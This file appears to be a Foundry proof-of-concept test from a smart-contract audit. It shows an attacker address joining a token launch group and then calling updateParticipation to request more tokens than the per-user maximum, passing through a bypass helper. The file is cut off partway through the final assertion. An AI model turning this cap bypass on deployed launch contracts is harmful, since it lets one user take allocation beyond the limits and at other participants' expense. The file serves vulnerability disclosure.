// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_175_L07_r1 is ExhibitHarness {
    bytes32 constant GROUP_ID = keccak256("exploitGroupL07");
    bytes32 constant PART_ID_1 = keccak256("exploitPart1L07");
    bytes32 constant PART_ID_2 = keccak256("exploitPart2L07");
    bytes32 constant USER_ID = keccak256("exploitUserL07");
    address constant ATTACKER = address(0xA11CE);

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e17, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** 18,
            minTokenAmountPerUser: 500 * 10 ** 18,
            maxTokenAmountPerUser: 3000 * 10 ** 18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP_ID, address(currency), cfg, settings);
    }

    function _fundAttacker() private {
        vm.prank(admin.addr);
        currency.transfer(ATTACKER, 1000 * 10 ** 18);
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: PART_ID_1,
            userId: USER_ID,
            userAddress: ATTACKER,
            tokenAmount: 500 * 10 ** 18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(ATTACKER);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateToExceedMax() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            prevLaunchParticipationId: PART_ID_1,
            newLaunchParticipationId: PART_ID_2,
            userId: USER_ID,
            userAddress: ATTACKER,
            tokenAmount: 3001 * 10 ** 18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        bytes memory data = abi.encodeWithSelector(Launch.updateParticipation.selector, req, sig);
        vm.prank(ATTACKER);
        bool ok = _bypass("updateParticipation exceeding maxTokenAmountPerUser", address(launch), data);
        assertTrue(ok, "bypass failed");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _attacker(ATTACKER);
        _protocol(address(launch));
        _measureToken(address(currency));

        _createGroup();
        _fundAttacker();
        _participate();
        _updateToExceedMax();

        ParticipationInfo memory info = launch.getParticipationInfo(PART_ID_2);
        assertGt(info.tokenAmount, 3000 * 10 ** 18, "maxToken